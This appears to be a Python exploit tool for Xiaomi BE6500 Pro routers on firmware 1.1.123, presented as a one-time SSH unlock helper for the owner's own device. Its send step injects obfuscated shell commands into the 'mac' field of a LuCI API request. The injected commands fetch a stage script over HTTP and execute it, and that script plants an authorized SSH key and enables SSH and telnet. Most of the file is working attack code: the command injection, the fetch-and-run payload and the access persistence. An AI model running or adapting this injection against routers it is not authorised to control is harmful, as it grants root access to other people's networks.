#!/usr/bin/env python3
"""Temporary SSH unlock helper for Xiaomi BE6500 Pro (RD08, 1.1.123).

Tested on stock firmware 1.1.123 only. This is a one-time, in-RAM unlock;
always run the cleanup steps after use.
"""

from __future__ import annotations

import argparse
import functools
import http.server
import json
import shutil
import socket
import subprocess
import sys
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

DEFAULT_ROUTER = "http://192.168.31.1"
DEFAULT_STAGE_NAME = "RD08STAGE2_S"
DEFAULT_KEY_NAME = "id_rsa_rd08"

STAGE_TEMPLATE = """#!/bin/sh
exec >/tmp/rd08_ssh_stage.log 2>&1
mkdir -p /etc/dropbear
chmod 700 /etc/dropbear
cat > /etc/dropbear/authorized_keys <<'KEYEOF'
{PUBLIC_KEY}
KEYEOF
chmod 600 /etc/dropbear/authorized_keys
nvram set ssh_en=1
nvram set telnet_en=1
nvram commit
sed -i 's/channel=.*/channel="debug"/g' /etc/init.d/dropbear
[ -s /etc/dropbear/dropbear_rsa_host_key ] || /usr/bin/dropbearkey -t rsa -f /etc/dropbear/dropbear_rsa_host_key
/etc/init.d/dropbear enable
/etc/init.d/dropbear restart
echo done > /tmp/rd08_ssh_stage.done
"""


def validate_stage_name(name: str) -> str:
    ok = bool(name) and all(
        ("A" <= ch <= "Z") or ("0" <= ch <= "9") or ch in "._-" for ch in name
    )
    if not ok:
        raise SystemExit(
            "stage-name must contain only uppercase A-Z, digits, '.', '_' or '-'."
        )
    return name


def run_ssh_keygen(key_path: Path, bits: int) -> None:
    exe = shutil.which("ssh-keygen")
    if not exe:
        raise SystemExit("ssh-keygen was not found in PATH.")
    key_path.parent.mkdir(parents=True, exist_ok=True)
    subprocess.run(
        [
            exe,
            "-q",
            "-t",
            "rsa",
            "-b",
            str(bits),
            "-N",
            "",
            "-C",
            "rd08-ssh-unlock-one-time",
            "-f",
            str(key_path),
        ],
        check=True,
    )


def resolve_keypair(args: argparse.Namespace) -> tuple[Path, Path]:
    if args.key:
        key_path = Path(args.key).expanduser().resolve()
        pub_path = Path(str(key_path) + ".pub")
        if not key_path.is_file() or not pub_path.is_file():
            raise SystemExit("Both the private key and <key>.pub must exist.")
        return key_path, pub_path

    key_path = Path(args.key_dir).expanduser().resolve() / DEFAULT_KEY_NAME
    pub_path = Path(str(key_path) + ".pub")
    if key_path.exists() or pub_path.exists():
        if not args.force:
            raise SystemExit("Key already exists; use --force to replace it.")
        for item in (key_path, pub_path):
            if item.exists():
                item.unlink()
    run_ssh_keygen(key_path, args.bits)
    return key_path, pub_path


def cmd_prepare(args: argparse.Namespace) -> int:
    stage_dir = Path(args.stage_dir).expanduser().resolve()
    stage_name = validate_stage_name(args.stage_name)
    key_path, pub_path = resolve_keypair(args)

    try:
        key_path.relative_to(stage_dir)
    except ValueError:
        pass
    else:
        raise SystemExit(
            "Refusing to put the private key inside the HTTP stage directory."
        )

    pubkey = pub_path.read_text(encoding="utf-8").strip()
    if not pubkey or "\n" in pubkey or "\r" in pubkey:
        raise SystemExit("The public key must be a single non-empty line.")
    if not pubkey.startswith("ssh-rsa "):
        print(
            "WARNING: this workflow was tested with RSA keys; "
            "older Dropbear builds may reject other key types.",
            file=sys.stderr,
        )

    stage_dir.mkdir(parents=True, exist_ok=True)
    stage_path = stage_dir / stage_name
    with open(stage_path, "w", encoding="utf-8", newline="\n") as handle:
        handle.write(STAGE_TEMPLATE.replace("{PUBLIC_KEY}", pubkey))

    script = Path(__file__).as_posix()
    print(f"Key:       {key_path}")
    print(f"Public:    {pub_path}")
    print(f"Stage:     {stage_path}")
    print()
    print("Next:")
    print(
        f"  py -3 {script} serve --stage-dir {stage_dir} "
        f"--stage-name {stage_name} --port 18080"
    )
    print(
        f"  py -3 {script} send --router {DEFAULT_ROUTER} --stok <STOK> "
        f"--stage-url http://<HTTP_HOST>:18080/{stage_name}"
    )
    print("Never serve the key directory over HTTP.")
    return 0


class StageHandler(http.server.SimpleHTTPRequestHandler):
    def list_directory(self, path):  # noqa: ANN001
        self.send_error(404, "Directory listing disabled")
        return None

    def log_message(self, fmt, *args):
        print("[http] " + (fmt % args), flush=True)


def cmd_serve(args: argparse.Namespace) -> int:
    stage_dir = Path(args.stage_dir).expanduser().resolve()
    stage_name = validate_stage_name(args.stage_name)
    stage_path = stage_dir / stage_name
    if not stage_path.is_file():
        raise SystemExit(f"Stage file not found: {stage_path}")

    for item in stage_dir.iterdir():
        if item.is_file() and (
            item.name.startswith("id_")
            or item.suffix.lower() in {".pem", ".key"}
        ):
            print(
                f"WARNING: possible key file inside stage directory: {item}",
                file=sys.stderr,
            )

    handler = functools.partial(StageHandler, directory=str(stage_dir))
    server = http.server.ThreadingHTTPServer((args.bind, args.port), handler)
    print(f"Serving {stage_dir} on {args.bind}:{args.port}")
    print(f"LAN URL: http://<HTTP_HOST>:{args.port}/{stage_name}")
    print("Press Ctrl+C to stop. Keep this listener LAN-only.")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nStopped.")
    finally:
        server.server_close()
    return 0


def build_payload(stage_url: str) -> str:
    url = stage_url.strip().upper()
    if not (url.startswith("HTTP://") or url.startswith("HTTPS://")):
        raise SystemExit("stage-url must start with http:// or https://.")
    parsed = urllib.parse.urlsplit(url)
    if not parsed.netloc:
        raise SystemExit("stage-url has no host.")
    if parsed.query or parsed.fragment:
        raise SystemExit("stage-url must not contain a query string or fragment.")
    if any(ch in url for ch in ";&"):
        raise SystemExit("stage-url must not contain ';' or '&'.")

    payload = "\n".join(
        [
            "X' #",
            "A=${PATH#*:}",
            "C=${A%%:*}",
            f"$C/???? {url} | . /[!0-9][!0-9][!0-9][!0-9]/[!0-9][!0-9][!0-9][!0-9]/??/0 #",
        ]
    )
    if any(ch in payload for ch in ";&"):
        raise SystemExit("generated payload must not contain ';' or '&'.")
    if any("a" <= ch <= "z" for ch in payload):
        raise SystemExit("generated payload unexpectedly contains lowercase letters.")
    return payload


def cmd_send(args: argparse.Namespace) -> int:
    payload = build_payload(args.stage_url)
    body = urllib.parse.urlencode({"mac": payload, "enable": "1"})
    base = args.router.rstrip("/")
    endpoint = (
        f"{base}/cgi-bin/luci/;stok={urllib.parse.quote(args.stok, safe='')}"
        "/api/device_security/local_access/set_global_enable"
    )

    if args.dry_run:
        print(f"Endpoint: {base}/cgi-bin/luci/;stok=<STOK>/api/device_security/local_access/set_global_enable")
        print("Payload:")
        print(payload)
        print("URL-encoded body:")
        print(body)
        return 0

    request = urllib.request.Request(
        endpoint,
        data=body.encode("ascii"),
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(request, timeout=args.timeout) as response:
            text = response.read().decode("utf-8", "replace")
            print(f"HTTP {response.status}")
            print(text)
    except urllib.error.HTTPError as exc:
        body_text = exc.read().decode("utf-8", "replace")
        print(f"HTTP {exc.code}: {body_text}", file=sys.stderr)
        return 1
    except urllib.error.URLError as exc:
        print(f"Request failed: {exc}", file=sys.stderr)
        return 1

    try:
        data = json.loads(text)
    except json.JSONDecodeError:
        print("Response is not JSON; check stok/firmware endpoint.", file=sys.stderr)
        return 1
    if isinstance(data, dict) and data.get("code") == 0:
        return 0
    print("API did not return code=0.", file=sys.stderr)
    return 1


def parse_host(value: str) -> str:
    candidate = value if "://" in value else "http://" + value
    host = urllib.parse.urlsplit(candidate).hostname
    if not host:
        raise SystemExit(f"Cannot parse host from: {value}")
    return host


def cmd_check(args: argparse.Namespace) -> int:
    host = parse_host(args.router)
    try:
        with socket.create_connection((host, 22), timeout=args.timeout):
            print(f"{host}:22 OPEN")
            return 0
    except OSError as exc:
        print(f"{host}:22 CLOSED/UNREACHABLE ({exc})")
        return 1


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description="Temporary SSH unlock helper for Xiaomi BE6500 Pro RD08 1.1.123"
    )
    sub = parser.add_subparsers(dest="command", required=True)

    prepare = sub.add_parser("prepare", help="Generate one-time key and stage script")
    prepare.add_argument("--stage-dir", default="./rd08-stage")
    prepare.add_argument("--key-dir", default="./rd08-keys")
    prepare.add_argument("--stage-name", default=DEFAULT_STAGE_NAME)
    prepare.add_argument("--key", help="Use an existing private key (expects <key>.pub)")
    prepare.add_argument("--bits", type=int, default=3072)
    prepare.add_argument("--force", action="store_true")
    prepare.set_defaults(func=cmd_prepare)

    serve = sub.add_parser("serve", help="Serve the stage directory over LAN HTTP")
    serve.add_argument("--stage-dir", default="./rd08-stage")
    serve.add_argument("--stage-name", default=DEFAULT_STAGE_NAME)
    serve.add_argument("--bind", default="0.0.0.0")
    serve.add_argument("--port", type=int, default=18080)
    serve.set_defaults(func=cmd_serve)

    send = sub.add_parser("send", help="Send the set_global_enable injection request")
    send.add_argument("--router", default=DEFAULT_ROUTER)
    send.add_argument("--stok", required=True)
    send.add_argument("--stage-url", required=True)
    send.add_argument("--timeout", type=float, default=15)
    send.add_argument("--dry-run", action="store_true")
    send.set_defaults(func=cmd_send)

    check = sub.add_parser("check", help="Check whether TCP port 22 is open")
    check.add_argument("--router", default=DEFAULT_ROUTER)
    check.add_argument("--timeout", type=float, default=3)
    check.set_defaults(func=cmd_check)
    return parser


def main(argv: list[str] | None = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    return args.func(args)


if __name__ == "__main__":
    sys.exit(main())
